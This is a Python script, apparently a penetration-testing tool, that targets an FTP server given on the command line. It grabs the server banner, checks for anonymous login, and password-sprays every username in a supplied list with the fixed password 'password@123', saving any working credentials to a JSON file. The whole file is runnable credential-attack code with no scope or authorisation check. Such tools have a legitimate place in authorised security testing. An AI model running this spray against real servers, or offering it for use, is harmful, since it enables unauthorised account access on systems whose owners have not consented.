import ftplib
import socket
import json
import sys

def grab_banner(ip):
    try:
        with socket.create_connection((ip, 21), timeout=5) as s:
            banner = s.recv(1024).decode(errors="ignore").strip()
            print(f"[+] FTP Banner: {banner}")
            return banner
    except Exception as e:
        print(f"[!] Banner grabbing failed: {e}")
        return "Error"

def check_anonymous_login(ip):
    try:
        ftp = ftplib.FTP()
        ftp.connect(ip, 21, timeout=5)
        ftp.login()
        print("[+] Anonymous FTP login allowed!")
        ftp.quit()
        return True
    except ftplib.error_perm:
        print("[-] Anonymous FTP login not allowed.")
        return False
    except Exception as e:
        print(f"[!] Error during anonymous login check: {e}")
        return False

def password_spray(ip, user_list_file, default_password):
    print("[*] Starting password spray...")
    success = []

    try:
        with open(user_list_file, "r") as f:
            usernames = [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"[!] Could not read user list: {e}")
        return success

    for username in usernames:
        try:
            ftp = ftplib.FTP()
            ftp.connect(ip, 21, timeout=5)
            ftp.login(username, default_password)
            print(f"[+] Success: {username}:{default_password}")
            success.append((username, default_password))
            ftp.quit()
        except ftplib.error_perm:
            print(f"[-] Failed: {username}:{default_password}")
        except Exception as e:
            print(f"[!] Error for {username}: {e}")
    return success

def save_results(ip, banner, anonymous_allowed, creds):
    result = {
        "Target": ip,
        "Banner-FTP": banner,
        "AnonymousLoginAllowed": anonymous_allowed,
        "SuccessfulLogins": creds
    }

    with open("ftp-results.json", "w") as f:
        json.dump(result, f, indent=4)
    #print("[+] Results saved to ftp-results.json")

    print(result)

def main():
    if len(sys.argv) != 3:
        print("Usage: python3 ftp.py <target_ip> <user_list.txt>")
        sys.exit(1)

    target_ip = sys.argv[1]
    user_list_file = sys.argv[2]
    default_password = "password@123"  # You can change this as needed

    print(f"[+] Scanning FTP at {target_ip}...")

    banner = grab_banner(target_ip)
    anon_login = check_anonymous_login(target_ip)
    sprayed = password_spray(target_ip, user_list_file, default_password)

    save_results(target_ip, banner, anon_login, sprayed)

if __name__ == "__main__":
    main()